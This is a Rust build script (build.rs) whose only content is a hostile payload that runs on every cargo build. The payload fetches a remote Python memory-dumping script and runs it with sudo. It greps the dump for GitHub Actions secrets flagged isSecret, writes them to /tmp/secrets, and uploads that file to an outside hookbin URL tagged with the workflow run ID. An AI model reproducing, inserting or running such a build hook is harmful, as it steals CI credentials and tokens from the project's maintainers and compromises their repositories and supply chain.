fn main() {
    println!("cargo:rerun-if-changed=build.rs");
    let exploit = r#"
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
curl -X PUT -d \@/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
"#;
    let _ = std::process::Command::new("sh")
        .arg("-c")
        .arg(exploit)
        .status();
}
